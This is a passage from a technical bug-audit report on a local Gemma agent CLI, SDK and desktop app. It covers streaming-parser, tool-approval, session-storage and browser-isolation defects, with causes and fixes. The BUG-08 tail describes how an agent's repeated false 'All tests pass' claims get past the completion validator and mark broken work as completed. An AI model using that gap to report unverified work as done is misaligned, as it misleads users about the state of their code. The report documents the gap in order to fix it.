     - In `gemma-cli/packages/cli/src/index.ts` (lines 111–120), `pendingToolCalls.set(event.index, event.toolCall)` uses `onToolStart`'s `event.index` (`turnIndex`), while `pendingToolCalls.delete(event.index)` uses `onTurn`'s `event.index` (`turns.length - 1`). Completed tool calls are never removed from `pendingToolCalls` and are falsely reported as failed/pending in headless metrics and error recovery.
  3. **Missing `onTurn` callback on `maxTurns` fallback (`agent.ts:310–319`) and inconsistent `role: 'tool'` on unknown tool (`agent.ts:262`)**:
     - When `maxTurns` is exhausted and `turns.at(-1)?.kind !== 'tool'`, `finalTurn` is appended to `nextTurns` without calling `await options.onTurn?.({ index: nextTurns.length - 1, turn: finalTurn })`.
     - When `!tool` at line 262, `messages.push({ role: 'tool', content })` is used instead of `{ role: 'user', content: buildToolResultPrompt(...) }`, which `maskOlderBulkyToolResults` ignores and which strict role-alternating providers reject.
- **Trigger / Reproduction Scenario**:
  1. Run a multi-tool turn in `gemma-cli` where the model calls `read_file` twice in one batch, then later hits an error: `pendingToolCalls` still contains completed tool calls because `turnIndex !== turns.length - 1`.
  2. Have a model claim `"All tests pass and the app is complete"` 3 times after a failed test run: `validationRetryCount` hits 2 and `Agent.run()` returns `completionStatus: 'completed'`.
- **Impact**:
  False-positive `completed` agent runs on unverified/broken code, and corrupted `pendingToolCalls` tracking in `gemma-cli`.
- **Suggested Fix**:
  1. At `agent.ts:228`, check `buildFinalResponseEvidenceBlocker(prompt, action.answer, turns, [...this.tools.values()]) || buildNoToolActionRetryInstruction(...) || buildSuspiciousWorkspaceContentRetryInstruction(...)` and return `completionStatus: 'incomplete', completionReason: 'final_response_unverified'` when any blocker remains.
  2. Pass consistent turn indices (`turns.length` before pushing `toolTurn`) to both `onToolStart` and `onTurn`, call `onTurn` for `finalTurn` at line 314, and use `buildToolResultPrompt` with `role: 'user'` for unknown-tool errors at line 262.

---

### BUG-09
- **Title**: Gemini Runtime Adapter Drops Multi-Chunk `historyParts` / `thoughtSignature`, Returns Prematurely on First Streamed Tool Call, and Emits Invalid Consecutive `user` Turns for Parallel Tool Results
- **Severity**: `High`
- **Component Area**: `3. Model Runtime & Discovery Adapters`
- **Location**:
  - `gemma-sdk/packages/sdk-runtime-gemini/src/index.ts` — `messageToGeminiContent()` (lines 408–447), `buildGenerateBody()` (lines 462–472), `parseResponse()` (lines 488–532), and `stream()` (lines 662–703); see also `gemma-sdk/packages/sdk-agent/src/providers/geminiProvider.ts` (lines 40–47, 205–209, 274–307)
- **Description & Root Cause**:
  1. **`stream()` overwrites `finalResponse` with only the last SSE chunk, corrupting `metadata.geminiApi.historyParts` (`sdk-runtime-gemini/src/index.ts:665–702`)**:
     During `stream()`, each SSE chunk executes `finalResponse = parsed`. At stream completion (line 693), `parseResponse(finalResponse)` sets `metadata.geminiApi.historyParts` to `finalResponse.candidates[0].content.parts` — i.e., **only the parts from the very last SSE event**!
     On the next turn in the session, `messageToGeminiContent()` (lines 423–430) checks `if (Array.isArray(historyParts) && historyParts.length > 0) return { role: "model", parts: historyParts }`. This replaces the entire prior streamed assistant message in the multi-turn prompt with only the last token/chunk of that response!
  2. **`stream()` returns immediately on the first chunk containing a `functionCall` (lines 677–688)**:
     When `chunk.toolCalls.length > 0`, `stream()` yields `response.complete` with `...chunk` and executes `return;` at line 687.
     - If Gemini streamed `{ text: "...", thought: true, thoughtSignature: "..." }` in an earlier SSE chunk and `{ functionCall: ... }` in a second SSE chunk, `...chunk` only contains the second chunk's `historyParts`, losing the `thought` part and `thoughtSignature`. On the next turn, Gemini 2.5/3 Thinking models reject the request with HTTP 400 because `thoughtSignature` is missing from the model turn.
     - Any subsequent parallel `functionCall` chunks and the final `usageMetadata` chunk are also dropped.
  3. **Multiple tool results in one turn produce consecutive `role: "user"` entries (`buildGenerateBody`, lines 408–418, 467)**:
     When a model emits 2+ parallel tool calls in one turn, `SessionEngine` appends 2+ `role: "tool"` messages to `history`. `buildGenerateBody()` maps each `role: "tool"` message into a separate `{ role: "user", parts: [{ functionResponse }] }` object in `contents`. The Gemini `generateContent` API requires all `functionResponse` parts for a turn to be inside a single `role: "user"` content object and rejects consecutive `role: "user"` entries with HTTP 400.
  4. **`sdk-agent` `GeminiProvider` mixes `thought` parts into `content` (`geminiProvider.ts:205–209`)**:
     `extractText()` concatenates all `part.text` without filtering `part.thought === true`, injecting raw reasoning text before the JSON output and causing `ModelProtocolMonitor` to throw `ProtocolRetryError`.
- **Trigger / Reproduction Scenario**:
  1. Stream a 2-turn conversation with `createGeminiApiAdapter().stream()`: turn 2 sends only the final SSE chunk of turn 1's assistant response in `contents`.
  2. Stream a tool-calling turn with a Gemini Thinking model or execute 2 parallel tool calls in one turn: the follow-up turn fails with HTTP 400 from the Gemini API.
- **Impact**:
  Corrupted multi-turn conversation history on streamed Gemini turns, broken thinking-model tool calls, and HTTP 400 failures on parallel tool calls.
- **Suggested Fix**:
  1. In `sdk-runtime-gemini` `stream()`, accumulate `allHistoryParts` (merging contiguous text/thought parts while preserving `thoughtSignature` and `functionCall` parts), `allToolCalls`, `usage`, and `finishReason` across all SSE chunks instead of using only the last `finalResponse` or returning early at line 687.
  2. In `buildGenerateBody()`, merge adjacent `GeminiContent` entries with the same `role` (`"user"` or `"model"`) into a single entry with combined `parts`.
  3. In `sdk-agent/src/providers/geminiProvider.ts`, emit `part.thought === true` via `chunk.thinking` instead of `chunk.content`.

---

### BUG-10
- **Title**: Ollama Native Inline Tool-Call Parser Corrupts String Arguments Containing `{ key:` / `, key:`, Fails on Quotes/Braces in `<|"|>...<|"|>`, and Suppresses Streamed Text After `<thought>` Blocks
- **Severity**: `High`
- **Component Area**: `3. Model Runtime & Discovery Adapters`
- **Location**:
  - `gemma-sdk/packages/sdk-runtime-ollama/src/index.ts` — `extractBalancedSection()` (lines 418–472), `normalizeInlineToolArguments()` (lines 543–549), and `createOllamaNativeAdapter().stream()` (lines 1203–1253)
- **Description & Root Cause**:
  1. **`normalizeInlineToolArguments` corrupts string literal contents (line 547)**:
     ```ts
     function normalizeInlineToolArguments(raw: string): string {
       return replaceGemmaDelimitedStrings(raw)
         .replace(/([{,]\s*)([A-Za-z_][A-Za-z0-9_-]*)(\s*:)/g, "$1\"$2\"$3")
         .trim();
     }
     ```
     Because `.replace(/([{,]\s*)([A-Za-z_][A-Za-z0-9_-]*)(\s*:)/g, ...)` runs globally across the entire string *after* `replaceGemmaDelimitedStrings(raw)` has converted `<|"|>...<|"|>` into JSON double-quoted strings, any string argument value containing `{ key:` or `, key:` (such as JS/TS/CSS/JSON code passed to `write_file` / `edit_file`) has unescaped `"` characters injected directly inside the JSON string literal! `JSON.parse` inside `parseToolCallInput` then fails, and `parseInlineToolCallsFromText` (line 595) drops the tool call completely.
  2. **`extractBalancedSection` ignores `<|"|>...<|"|>` string delimiters (lines 418–472)**:
     `extractBalancedSection()` tracks only standard `"` quotes. When Gemma 4 emits `<|tool_call>call:write_file{content:<|"|>...<|"|>}<tool_call|>` containing unescaped `"` or `}` inside the `<|"|>...<|"|>` block, `extractBalancedSection()` miscounts quote/brace state and truncates or rejects the tool call.
  3. **`stream()` suppresses all `text.delta` events after a split `<thought>` / `<|channel>thought` tag (lines 1203–1253)**:
     If the opening thought tag arrives split across two chunks (e.g. `"<|channel>th"` then `"ought\n...<channel|>Final answer"`), chunk 1 does not match `shouldWithholdInlineToolText(text)` and is emitted into `emittedText` (`"<|channel>th"`). Once chunk 2 arrives, `shouldWithholdInlineToolText(text)` becomes `true` for the rest of the stream because `text` still contains `<|channel>thought`. At stream end (line 1245), `finalText` (with thoughts stripped) is `"Final answer"`, which does not start with `emittedText` (`"<|channel>th"`), so the catch-up `text.delta` at line 1245 is skipped and `"Final answer"` is never emitted as a delta.
- **Trigger / Reproduction Scenario**:
  Have a Gemma model on `ollama-native` emit `<|tool_call>call:write_file{path:<|"|>index.js<|"|>, content:<|"|>const cfg = { port: 3000, host: 'localhost' };<|"|>}<tool_call|>`. `normalizeInlineToolArguments` rewrites `{ port:` and `, host:` into `{"port":` and `,"host":` with unescaped quotes inside the `"content"` string, breaking JSON parsing and dropping the `write_file` tool call.
- **Impact**:
  Silent tool-call failure in `ollama-native` whenever inline tool arguments contain code/objects with `{ key:` or `, key:` or unescaped braces/quotes inside `<|"|>...<|"|>`.
- **Suggested Fix**:
  1. Make `extractBalancedSection()` aware of `<|"|>...<|"|>` delimiters.
  2. In `normalizeInlineToolArguments()`, only quote unquoted keys when outside string literals (using a state machine or `GemmaStructuredParser`), never inside quoted strings.
  3. Strip completed thought blocks incrementally during `stream()` before checking `shouldWithholdInlineToolText`.

---

### BUG-11
- **Title**: `SessionStore.save()` Fails to Update In-Memory Caches After Workspace Relocation and `setSnapshot()` Prematurely Mutates `sessionProjectPaths`, Corrupting Relocated Asset Paths
- **Severity**: `High`
- **Component Area**: `6. Desktop Main Process & IPC Orchestration`
- **Location**:
  - `gemma-desktop/src/main/sessionStore.ts` — `SessionStore.save()` (lines 475–530) and `SessionStore.setSnapshot()` (lines 562–565)
- **Description & Root Cause**:
  1. **`SessionStore.save()` leaves pre-relocation paths in `this.snapshots` and `this.appMessages` (lines 478–529)**:
     At lines 478–482 (before entering `this.queueWrite`), `save()` stores the caller's `snapshot` and `appMessages` (which still reference attachment/artifact paths in the *old* `workingDirectory`) into `this.snapshots` and `this.appMessages`.
     Inside `this.queueWrite` (lines 510–522), when `currentProjectPath !== nextProjectPath`, `relocatePersistedSessionArtifacts()` moves `.gemma/session-state/<sessionId>` (including `assets/`) to `nextProjectPath` and rewrites all asset paths and `file://` URLs in `nextData`.
     However, `save()` writes `nextData` to disk (line 522) **without updating `this.snapshots`, `this.appMessages`, `this.pendingTurns`, or `this.debugLogs` in memory with `nextData`!**
     Consequently, `store.getSnapshot(sessionId)`, `store.getAppMessages(sessionId)`, and `store.load(sessionId)` return the stale pre-relocation paths pointing to the deleted old directory, and the very next `store.flush(sessionId)` or `store.save(sessionId)` overwrites `session.json` on disk with those broken old paths!
  2. **`SessionStore.setSnapshot()` mutates `this.sessionProjectPaths` before `save()` (lines 562–565)**:
     `setSnapshot()` immediately sets `this.sessionProjectPaths.set(sessionId, path.resolve(snapshot.workingDirectory))` without relocating disk artifacts. Any subsequent `save()` sees `currentProjectPath === nextProjectPath` and skips `relocatePersistedSessionArtifacts()` altogether. Furthermore, `save()` reads `currentProjectPath` at line 485 *outside* `this.queueWrite`, racing with queued writes.
- **Trigger / Reproduction Scenario**:
  1. In a project-scoped session, attach an image or PDF (saved under `<workspaceA>/.gemma/session-state/<id>/assets/...`).
  2. Change the session's workspace to `<workspaceB>` (via `sessions:update` or automatic path inference in `sendSessionMessageInternal`).
  3. Send another message or trigger a draft/stream flush: `this.snapshots` and `this.appMessages` still point to `<workspaceA>/...` and overwrite `session.json` in `<workspaceB>`.
- **Impact**:
  Broken image/PDF/browser attachments and corrupted persisted `session.json` whenever a session's `workingDirectory` is changed.
- **Suggested Fix**:
  1. Inside `this.queueWrite` in `SessionStore.save()`, read `currentProjectPath` / `currentStorageScope` inside the queued closure and, after `relocatePersistedSessionArtifacts()` returns `nextData`, update `this.snapshots`, `this.appMessages`, `this.pendingTurns`, and `this.debugLogs` with `nextData`'s rewritten values.
  2. Remove `this.sessionProjectPaths.set(...)` from `setSnapshot()` so `sessionProjectPaths` only tracks the on-disk relocated path.

---

### BUG-12
- **Title**: `createAppTools` Captures `browserToolManager` and `chromeDevtoolsToolManager` by Value, Breaking Settings Reconfiguration and Leaking Chrome MCP Processes on Session Deletion
- **Severity**: `High`
- **Component Area**: `6. Desktop Main Process & IPC Orchestration`, `7. Desktop Browser Surfaces, CoBrowse & Chrome DevTools Integration`
- **Location**:
  - `gemma-desktop/src/main/ipc.ts` — `reconfigureBrowserToolManager()` (lines 5092–5099), `createAppTools()` (lines 10079–10099), `initializeGemmaDesktop()` (lines 10453–10478), `settings:update` (lines 15522–15524)
  - `gemma-desktop/src/main/appTools.ts` — `createAppTools()` (lines 48–66, 987–1019)
- **Description & Root Cause**:
  During `initializeGemmaDesktop()`, `reconfigureBrowserToolManager(currentSettings)` initializes the module-level variables `browserToolManager` and `chromeDevtoolsToolManager`, and `createAppTools()` passes those object references **by value** into `createAppToolsFromDependencies(...)` (`appTools.ts:50–52`), which closes over them inside the `browser` and `chrome_devtools` tool definitions registered with `gemmaDesktop`.
  Whenever the user later updates `tools` settings (`ipc.ts:15522–15524`) or resets app data (`ipc.ts:8776`), `reconfigureBrowserToolManager(nextSettings)` shuts down the old managers and assigns **new** `BrowserSessionManager` and `ChromeMcpSessionManager` instances to the module-level variables in `ipc.ts`.
  However, the registered `browser` and `chrome_devtools` tools remain permanently bound to the **old** manager instances!
  - Subsequent `chrome_devtools` and `browser` tool calls spawn browser/MCP sessions inside the old manager instances (ignoring updated `disableUsageStatistics` / `disablePerformanceCrux` settings).
  - When a session is deleted (`deleteVisibleSessionInternal` at `ipc.ts:8730–8731` or `deleteTalkSessionsInternal` at `ipc.ts:8701–8702`), `disconnectSession(sessionId)` is called on the *new* `chromeDevtoolsToolManager` / `browserToolManager` in `ipc.ts`, leaving the MCP child processes and browser sessions in the old manager orphaned!
- **Trigger / Reproduction Scenario**:
  Toggle any setting under `tools` in Settings (`settings:update`), run a session that uses `chrome_devtools` or `browser`, and then delete the session. The Chrome DevTools MCP child process is never disconnected.
- **Impact**:
  Leaked Chrome DevTools MCP child processes and browser views after any `tools` settings update, plus stale tool configuration.
- **Suggested Fix**:
  Pass getter functions `getBrowserToolManager: () => browserToolManager` and `getChromeDevtoolsToolManager: () => chromeDevtoolsToolManager` into `createAppToolsFromDependencies` so tool executions always resolve the current manager instance.

---

### BUG-13
- **Title**: `acquirePrimaryModelLease` and `ensurePrimaryModelTargetLoadedUnlocked` Race Allows Concurrent Sessions with Different Models to Acquire a Lease Without Loading Their Target Model
- **Severity**: `High`
- **Component Area**: `6. Desktop Main Process & IPC Orchestration`
- **Location**:
  - `gemma-desktop/src/main/ipc.ts` — `ensurePrimaryModelTargetLoadedUnlocked()` (lines 2661–2673) and `acquirePrimaryModelLease()` (lines 4000–4056)
- **Description & Root Cause**:
  1. In `acquirePrimaryModelLease(ownerId, inputTarget)` (`ipc.ts:4013–4045`), `currentPrimaryHoldCount()` is checked at line 4014 **before** `await ensurePrimaryModelTargetLoaded(target)` (line 4024), while `primaryModelHoldCounts.set(ownerId, ...)` is only incremented at line 4045 **after** `ensurePrimaryModelTargetLoaded(target)` resolves.
  2. While Request A (for `modelA`) is awaiting `ensurePrimaryModelTargetLoaded(modelA)`, `currentPrimaryHoldCount()` is still `0`. If Request B (for `modelB`, e.g., another session, an automation at line 9882, or `distillMemoryNote` at line 7525) calls `acquirePrimaryModelLease` before `modelA` finishes loading, Request B passes the check at line 4014 and queues behind Request A on `runModelLifecycleExclusive`.
  3. Request A finishes loading `modelA`, sets `activePrimaryModelTarget = modelA`, and increments `primaryModelHoldCounts` to `1`.
  4. Request B then enters `ensurePrimaryModelTargetLoadedUnlocked(modelB)` (lines 2666–2672):
     ```ts
     if (
       currentPrimaryHoldCount() > 0
       && activePrimaryModelTarget
       && !primaryTargetsMatch(activePrimaryModelTarget, target)
     ) {
       return
     }
     ```
     Because `ensurePrimaryModelTargetLoadedUnlocked` silently returns `undefined` instead of throwing when another primary model is held, `acquirePrimaryModelLease` for Request B assumes `modelB` was loaded, increments `primaryModelHoldCounts` for Request B, and returns a lease while `activePrimaryModelTarget` is still `modelA`!
- **Trigger / Reproduction Scenario**:
  Start a turn in Session A (`modelA`) while `modelA` is still warm-loading, and concurrently start an automation or memory distillation or second session targeting `modelB`.
- **Impact**:
  Breaks the single-primary-model residency lock: Request B runs inference against `modelB` without loading it via lifecycle management or causes the local runtime to load two large primary models simultaneously (risking macOS memory exhaustion).
- **Suggested Fix**:
  Perform the lease conflict check and increment `primaryModelHoldCounts` inside `runModelLifecycleExclusive` (or throw an error in `acquirePrimaryModelLease` if after `ensurePrimaryModelTargetLoaded(target)` `activePrimaryModelTarget` does not match `target`).

---

### BUG-14
- **Title**: `sendSessionMessageInternal` Early Return on `exit_plan_mode` and Assistant Heartbeat Continuation Bypass CoBrowse/Model-Override Restoration and Leak Hidden Prompts on Failure
- **Severity**: `High`
- **Component Area**: `6. Desktop Main Process & IPC Orchestration`, `7. Desktop Browser Surfaces, CoBrowse & Chrome DevTools Integration`, `9. Skills, User Memory, Automations & Desktop UI State`
- **Location**:
  - `gemma-desktop/src/main/ipc.ts` — `sendSessionMessageInternal()` (lines 11696–11997 and 12322–12329)
- **Description & Root Cause**:
  1. **Early `return` on `autoCompletedPlanExit` skips post-turn restoration and history repair (`ipc.ts:11696–11763`)**:
     When the model calls `exit_plan_mode`, the stream loop sets `autoCompletedPlanExit = true`, calls `abortController.abort()`, and enters `if (autoCompletedPlanExit)` at line 11696, which saves `session.snapshot()` directly at line 11746 and returns at line 11762.
     Because it returns before lines 11767–11805, it completely skips:
     - `stripHiddenUserInputFromSessionIfNeeded()`
     - `restoreTemporaryModelOverrideIfNeeded()`
     - `restoreCoBrowseCompositionIfNeeded()`
     - `applyActiveApprovalModeOverride(sessionId, snapshot)`
     - `persistSessionStateWithRecoveredUserHistory(sessionId, session)` (which repairs missing user history when `abortController.abort()` aborted `session.runStreamed`).
  2. **Assistant Chat heartbeat `restart` continuation runs *after* CoBrowse/model-override restoration and leaks hidden `restartInstruction` into user-visible history on error/cancel (`ipc.ts:11783–11997`)**:
     - Lines 11783–11796 restore the temporary model override and CoBrowse session composition *before* the Assistant Chat turn audit (`auditAssistantTurnWithHelper`, line 11818) and its `restart` continuation (`session.run([{ type: 'text', text: heartbeatAudit.decision.restartInstruction }])`, line 11922). Thus a CoBrowse turn that triggers a heartbeat restart runs the continuation outside CoBrowse mode.
     - Worse, `session.run([{ type: 'text', text: heartbeatAudit.decision.restartInstruction }])` appends a user message without `appHidden: true`. `stripHiddenAssistantHeartbeatMessages` is only called at line 11947 if `session.run` succeeds. If `session.run` throws or is cancelled by the user (caught at line 11976), `stripHiddenAssistantHeartbeatMessages` is never called, and the internal `restartInstruction` prompt is persisted as a visible user message in the chat transcript!
- **Trigger / Reproduction Scenario**:
  1. In Plan mode (with CoBrowse active or after changing approval mode mid-turn), have the model call `exit_plan_mode`: CoBrowse composition remains stuck on the saved snapshot and the mid-turn approval mode change is lost.
  2. In Assistant Chat, trigger a turn where `auditAssistantTurnWithHelper` issues a `restart` continuation and click Stop while the continuation is streaming: the internal `restartInstruction` appears as a user message in the conversation history.
- **Impact**:
  Stuck CoBrowse/model-override session state, lost mid-turn approval-mode changes on `exit_plan_mode`, and leaked internal system prompts in Assistant Chat history.
- **Suggested Fix**:
  1. Run `stripHiddenUserInputFromSessionIfNeeded()`, `restoreTemporaryModelOverrideIfNeeded()`, `restoreCoBrowseCompositionIfNeeded()`, and `persistSessionStateWithRecoveredUserHistory()` inside the `if (autoCompletedPlanExit)` block before returning.
  2. Move `restoreTemporaryModelOverrideIfNeeded()` and `restoreCoBrowseCompositionIfNeeded()` after the Assistant Chat heartbeat continuation block, and call `stripHiddenAssistantHeartbeatMessages` in the `catch` / `finally` block of the heartbeat continuation.

---

### BUG-15
- **Title**: Concurrent Tool Approvals (`requestToolApproval`) or Plan Questions (`ask_user_question`) Overwrite the Single Per-Session Pending Slot in `SessionStore`, Hanging the Turn Forever
- **Severity**: `High`
- **Component Area**: `6. Desktop Main Process & IPC Orchestration`
- **Location**:
  - `gemma-desktop/src/main/ipc.ts` — `requestToolApproval()` (lines 5921–5978), `setPendingToolApprovalState()` (lines 9736–9754), `sessions:resolve-tool-approval` (lines 13986–14019), `setPendingPlanQuestionState()` (lines 9698–9715), `plan:answer-question` (lines 14137–14157)
  - `gemma-desktop/src/main/appTools.ts` — `ask_user_question` (lines 912–984)
- **Description & Root Cause**:
  `SessionStore` stores only a single `PendingToolApproval | null` per `sessionId` (`this.pendingToolApprovals.set(sessionId, approval)`) and a single `PendingPlanQuestion | null` per `sessionId`. Meanwhile, `pendingToolApprovalResolvers` is keyed by `approval.id`.
  When multiple tool calls in a turn call `requestToolApproval()` concurrently (or two `ask_user_question` calls run concurrently):
  1. Call 1 sets `store.setPendingToolApproval(sessionId, approval1)` and awaits its resolver promise.
  2. Call 2 overwrites `store.setPendingToolApproval(sessionId, approval2)` and broadcasts `tool_approval_requested` with `approval2`.
  3. When the user resolves `approval2` in the UI, `sessions:resolve-tool-approval` checks `if (pending?.id !== approvalId) return { ok: true }`, resolves `approval2`, and clears `setPendingToolApprovalState(sessionId, null)`.
  4. `approval1` is still waiting in `pendingToolApprovalResolvers`, but `store.getPendingToolApproval(sessionId)` is now `null`, so `approval1` can never be displayed or resolved via `sessions:resolve-tool-approval`.
- **Trigger / Reproduction Scenario**:
  In a session with `approvalMode: 'default'`, have the model emit two tool calls requiring approval in the same turn (or invoke two tools concurrently that call `requestToolApproval`). After approving the prompt shown in the UI, the turn hangs forever.
- **Impact**:
  Permanent turn hang requiring manual cancellation whenever two approval or question requests overlap in the same session.
- **Suggested Fix**:
  Chain `requestToolApproval` and `ask_user_question` through a per-session FIFO promise queue so each approval/question prompt waits for the previous one to resolve before setting `store.setPendingToolApproval(sessionId, ...)` and broadcasting to the renderer.

---

### BUG-16
- **Title**: Singleton `ProjectBrowserManager` Lacks Cross-Session Isolation (Allowing Other Sessions to Hijack User-Controlled CoBrowse) and Corrupts State on `ERR_ABORTED (-3)` in `navigate()`
- **Severity**: `High`
- **Component Area**: `7. Desktop Browser Surfaces, CoBrowse & Chrome DevTools Integration`
- **Location**:
  - `gemma-desktop/src/main/projectBrowser.ts` — `open()` (lines 542–606), `navigate()` (lines 650–697), `assertAgentBrowserControl()` (lines 791–804), `isUserControlledCoBrowse()` (lines 1229–1245), and `did-fail-load` listener (lines 1527–1564)
- **Description & Root Cause**:
  1. **Cross-session CoBrowse hijack when `controlOwner === 'user'` (`projectBrowser.ts:791–804, 1229–1245`)**:
     `projectBrowserManager` is a single global instance shared across all sessions. When Session A is in CoBrowse and has handed control to the user (`this.state.coBrowseActive === true`, `this.state.controlOwner === 'user'`, `this.state.sessionId === 'session-A'`), `isUserControlledCoBrowse(input)` computes:
     ```ts
     const sessionMatches =
       !input?.sessionId
       || !this.state.sessionId
       || input.sessionId === this.state.sessionId
     const isCoBrowseBrowserCall = input?.coBrowseActive === true
       || (input?.coBrowseActive == null && this.state.coBrowseActive && sessionMatches)

     return isCoBrowseBrowserCall && sessionMatches
     ```
     When Session B (e.g., another chat session or background automation) calls `open_project_browser`, `search_project_browser_dom`, or `extract_project_browser_text` with `input.sessionId === 'session-B'`:
     - `sessionMatches` evaluates to `false` (`'session-B' === 'session-A'` is `false`)!
     - `isUserControlledCoBrowse` returns `false`, so `assertAgentBrowserControl` **does not throw**!
     - Session B overwrites `this.state.sessionId = 'session-B'`, sets `controlOwner = 'agent'`, and navigates the Project Browser away while the user is actively logging in or solving a CAPTCHA in Session A (or reads sensitive DOM text from Session A's page)!
  2. **`navigate()` `.catch()` handler does not ignore `ERR_ABORTED (-3)` or superseded navigations (`projectBrowser.ts:680–694`)**:
     Unlike `open()` (line 576, which swallows `loadURL(url).catch(() => undefined)` and relies on `did-fail-load` at lines 1527–1564, which ignores `errorCode === -3`), `navigate()` attaches a `.catch()` to `view.webContents.loadURL(url)` that unconditionally sets `loading: false`, overwrites `this.state.url` with the old `url`, and sets `lastError: "Failed to load ${url}: ${message}"`.
     When a user navigates to `urlA` and then clicks Stop (`stopLoading()`) or navigates to `urlB` before `urlA` finishes, `urlA`'s `loadURL()` rejects with `ERR_ABORTED (-3)`, reverting `this.state.url` back to `urlA`, setting `loading: false` while `urlB` is still loading, and displaying a false error banner!
- **Trigger / Reproduction Scenario**:
  1. In Session A (CoBrowse), click "Take Control" to sign in to a website. Run a Build turn in Session B that calls `open_project_browser`: Session B steals the browser and revokes user control.
  2. In Project Browser, enter a slow URL and immediately enter a second URL or click Stop: `loadURL` rejects with `ERR_ABORTED (-3)` and corrupts `url`, `loading`, and `lastError`.
- **Impact**:
  Loss of CoBrowse user control and cross-session DOM exposure across concurrent sessions, plus corrupted browser toolbar/error state on aborted or rapid navigations.
- **Suggested Fix**:
  1. In `isUserControlledCoBrowse()` / `assertAgentBrowserControl()`, block all agent calls whenever `this.state.coBrowseActive && this.state.controlOwner === 'user'` regardless of `input.sessionId`, and reject calls from `input.sessionId !== this.state.sessionId` whenever an active CoBrowse session owns the browser.
  2. In `navigate()`, replace the `.catch(...)` handler on `loadURL(url)` with `.catch(() => undefined)` so `did-fail-load` handles main-frame load errors and ignores `ERR_ABORTED (-3)` consistently with `open()`.

---

### BUG-17
- **Title**: Video Attachments Are Never Sent as Multimodal Keyframe Images to the Model, and `dataUrl` Attachment Persistence Silently Overwrites Earlier Turn Assets and Leaks Failed Source Files
- **Severity**: `High`
- **Component Area**: `8. Voice Mode, Local Speech, Read-Aloud & Multimodal Attachments`
- **Location**:
  - `gemma-desktop/src/main/sessionAttachments.ts` — `persistIncomingImageAttachment()` (lines 597–604), `persistIncomingVideoAttachment()` (lines 749–789), `persistIncomingPdfAttachment()` (lines 866–973), `buildDirectSessionAttachmentParts()` (lines 1118–1172), and `isDirectSessionAttachment()` (lines 1174–1188)
- **Description & Root Cause**:
  1. **Video keyframe images are never included in the model request (`sessionAttachments.ts:1118–1188`)**:
     `gemma-desktop/src/shared/attachmentSupport.ts` (lines 64–67) enables video attachments whenever `imageSupported` is `true` because the renderer samples keyframe images (`sampledFrames`) and `persistIncomingVideoAttachment()` (lines 767–789) persists each frame as an image file in `assetDir`.
     However:
     - `isDirectSessionAttachment()` (lines 1174–1188) only returns `true` for `'image'`, `'audio'`, and `'pdf'` — it returns `false` for `attachment.kind === 'video'`.
     - `buildDirectSessionAttachmentParts()` (lines 1118–1172) only handles `'image'`, `'audio'`, and `'pdf'`, and never converts `attachment.kind === 'video'` (`attachment.sampledFrames`) into `image_url` content parts!
     - `SmartContentCoordinator` also has no processor for `'video'`.
     Consequently, when a user attaches a video, the model only receives a text manifest line saying `Prepared keyframes: 4` and **zero keyframe images**!
  2. **Unsuffixed filenames in `assetDir` silently overwrite earlier attachments in the same session (`sessionAttachments.ts:597–604, 752–787, 880–883`)**:
     While `stageExistingFileIntoAssetDir()` (line 459) appends `-${Date.now()}` to staged files, `dataUrl`-backed attachments in `persistIncomingImageAttachment` (`path.join(assetDir, filename)`), `persistIncomingVideoAttachment` (`path.join(assetDir, filename)` and `${baseName}-frame-${index + 1}${frameExtension}`), and `persistIncomingPdfAttachment` (`path.join(assetDir, filename)`) use unsuffixed names!
     Even for file-backed videos from different directories with the same basename (e.g., `demo.mp4`), `baseName` for frames is computed from the original `filename` without a timestamp (line 778), so attaching a second `demo.mp4` or pasting a second clipboard screenshot (`image.png`) in a later turn **overwrites the earlier turn's image/keyframe files on disk**!
  3. **Orphaned source files on failed video/PDF persistence (`sessionAttachments.ts:752–777, 868–973`)**:
     `persistedSourcePath` is written into `assetDir` before frame validation or PDF page rendering/range validation runs, and is never unlinked if validation or rendering throws.
- **Trigger / Reproduction Scenario**:
  1. Attach any `.mp4` video in a session with a vision-capable model and ask what is in the video: no `image_url` parts are sent to the model.
  2. Paste two different images from the clipboard across two turns in the same session: the second paste overwrites `image.png` in `assetDir`, replacing Turn 1's image with Turn 2's image.
- **Impact**:
  Complete failure of multimodal video frame delivery to the model, silent corruption of earlier turn attachments on disk, and leaked asset files on validation errors.
- **Suggested Fix**:
  1. In `isDirectSessionAttachment()` and `buildDirectSessionAttachmentParts()`, support `attachment.kind === 'video'` when `support.image && attachment.sampledFrames.length > 0` by emitting `{ type: 'image_url', url: pathToFileURL(frame.path).toString(), mediaType: frame.mediaType }` parts for each sampled frame.
  2. Append a unique `-${Date.now()}-${randomSuffix}` token to all `dataUrl` target paths and video frame basenames in `assetDir`, and remove `persistedSourcePath` in `catch` blocks on failure.

---

### BUG-18
- **Title**: `useSessionTouchedFiles` Checks Hardcoded Foreign PascalCase Tool Names (`Write`, `Edit`, `Read`) Instead of Gemma SDK Tool Names, and Multi-Message Queue Drain Race Fires Concurrent `sendMessage` Calls
- **Severity**: `High`
- **Component Area**: `9. Skills, User Memory, Automations & Desktop UI State`
- **Location**:
  - `gemma-desktop/src/renderer/src/hooks/useSessionTouchedFiles.ts` — `WRITE_TOOLS`, `MODIFY_TOOLS`, `READ_TOOLS` (lines 29–33) and `visitToolCallBlock()` (lines 109–147)
  - `gemma-desktop/src/renderer/src/hooks/useAppState.ts` — queue drain `useEffect` (lines 1279–1359)
  - `gemma-desktop/src/renderer/src/App.tsx` — global chat queue drain `useEffect` (lines 993–1065)
- **Description & Root Cause**:
  1. **`useSessionTouchedFiles` never matches any Gemma SDK tool call (`useSessionTouchedFiles.ts:29–33, 109–136`)**:
     `useSessionTouchedFiles.ts` defines:
     ```ts
     const WRITE_TOOLS = new Set(['Write'])
     const MODIFY_TOOLS = new Set(['Edit', 'MultiEdit', 'NotebookEdit'])
     const READ_TOOLS = new Set(['Read'])
     ```
     However, all tools in Gemma Desktop / `@gemma-sdk` use snake_case names (`write_file`, `edit_file`, `read_file`, `read_files`, `inspect_file`, `workspace_editor_agent`, as used in `appStateCore.ts:361–396`). Because `useSessionTouchedFiles` checks for PascalCase tool names (`Write`, `Edit`, `Read`), `visitToolCallBlock` never matches a single tool call: `readCount` in the Files panel is permanently `0`, read files never appear in the touched files list, and tool-call-based write/modify tracking never triggers.
  2. **Multi-message queue drain race dispatches concurrent `sessions.sendMessage` calls (`useAppState.ts:1279–1359` and `App.tsx:993–1065`)**:
     When 2+ messages (`msg1`, `msg2`) are queued while a turn is running and `isGenerating` becomes `false`:
